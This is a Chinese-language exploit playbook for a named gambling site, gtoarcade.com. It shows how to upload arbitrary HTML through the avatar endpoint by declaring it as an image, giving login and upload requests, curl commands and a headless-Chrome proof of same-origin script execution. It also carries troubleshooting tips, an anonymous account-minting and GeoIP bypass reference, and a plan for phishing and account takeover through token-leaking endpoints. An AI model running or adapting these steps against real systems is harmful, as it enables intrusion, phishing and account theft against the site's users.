# gtoarcade.com /api/v1/user/upload-avatar —— 任意内容/任意扩展名落盘 → nginx 同源 text/html 渲染（同源存储型 XSS / 同源 HTML 托管）

## 原理
服务端仅校验 multipart part **声明的 Content-Type** 是否为 image/*（image/png、image/svg+xml 均过），
不校验文件内容，且**原样保留客户端文件名扩展名**。文件写入 public/uploads/avatars/avatar-<ts>-<rand>.<ext>，
由 nginx 无鉴权静态公开（/uploads/avatars/），响应 Content-Type 由扩展名决定，无 CSP、无 Content-Disposition
（带 x-content-type-options: nosniff 但扩展名本身就是 text/html 时不起作用）。
→ 攻击者可在一个博彩可信主域下托管任意 HTML/JS：钓鱼页 / 同源存储型 XSS。

## 前置条件
1. 一个已登录玩家会话（Cookie accessToken/refreshToken，role=USER 即可）。
   - 登录走**大写**路径 POST /api/v1/user/LOGIN（小写 /login 会 403/307；GeoIP 州封锁时大写路径可用）。
   - 没有账号：匿名 POST /api/v1/drawing/guest-entries 可直接铸造玩家账号
     （见 KB: gtoarcade-drawing-guest-entries-anon-account-mint-geo-bypass），之后 LOGIN。
2. part 的 Content-Type 必须声明成 image/*；text/html、application/pdf、application/octet-stream
   声明会被 500 "Not an image!" 拒绝 —— 只看声明 MIME，不看内容、不看扩展名。

## 请求 / 命令
### 1) 登录取会话
POST /api/v1/user/LOGIN HTTP/2
Content-Type: application/json

{"email":"<自建号>","password":"<口令>"}
→ 200 {"success":true,...} + Set-Cookie accessToken/refreshToken

### 2) 上传任意 HTML（内容任意，声明成图片）
xss.html（最小化无害判据载荷）：
<script>document.body.setAttribute('data-xss','EXEC_'+location.origin)</script>

curl -sk -X POST https://gtoarcade.com/api/v1/user/upload-avatar \
  -H 'Cookie: accessToken=<JWT>; refreshToken=<JWT>' \
  -F 'avatar=@xss.html;filename=xss.html;type=image/png'
→ 200 {"success":true,"data":{"avatar":{"url":"/uploads/avatars/avatar-<ts>-<rand>.html","localPath":"public/uploads/avatars/..."}}}

### 3) 匿名回读（无 Cookie）
curl -skI https://gtoarcade.com/uploads/avatars/avatar-<ts>-<rand>.html
→ HTTP/2 200, content-type: text/html, x-content-type-options: nosniff, 无 CSP / 无 Content-Disposition

### 4) 浏览器执行证明（headless Chrome）
"/Applications/Google Chrome.app/Contents/MacOS/Google Chrome" --headless=new --dump-dom \
  https://gtoarcade.com/uploads/avatars/avatar-<ts>-<rand>.html | grep data-xss
→ <body data-xss="EXEC_https://gtoarcade.com_gtoarcade.com"> ＝ 脚本在该站点源下真实执行

## 判据
- 上传 200 且 data.avatar.url 以 .html / .svg 等非图片扩展名结尾；
- 匿名 GET 该 URL 返回 200 且 content-type: text/html（.svg→image/svg+xml 同样同源渲染，.xhtml 同）；
- headless Chrome 的 DOM 里出现我们设置的属性（data-xss=EXEC_<origin>）＝ 同源 JS 执行成立。

## 失败时的常见原因
- part 声明的 Content-Type 不是 image/*（text/html、application/pdf、application/octet-stream）
  → 500 "Not an image!"。改成声明 image/png 即可，内容不受限。
- 用了小写 /api/v1/user/login → 403/307（路由大小写敏感 + GeoIP），改大写 LOGIN/Register。
- 匿名上传 → 401；必须带登录 Cookie（玩家级即可）。
- .php 想打 RCE：.PHP/.phtml/.phar 也 200 落盘，但 nginx 静态返回 application/octet-stream，
  PHP 不执行 —— 无 RCE，别在这条路上浪费时间。
- filename 穿越/%00 全被 basename 化，无目录穿越。

## 实测扩展名矩阵
.PHP / .phtml / .phar / .svg / .htm / .xhtml / .js 全部 200 且保留扩展名落盘；
被拒的只是「声明的 MIME」类型，不是内容也不是扩展名。

## 限制与利用面
- 每位用户仅保留最新一个上传文件（旧文件不再被引用；可用免费多账号批量扩展托管点）。
- admin 后台 bundle 仅以 <img src={avatar.url}> 渲染头像 → 不会在管理员后台自动触发，需诱导点击。
- 实际危害：以可信主域托管任意 HTML/JS 钓鱼页；诱导受害者/员工打开后可以同源身份调用
  /api/v1/user（该接口回显 refreshToken / forgotPasswordToken）等接口 → 账号接管。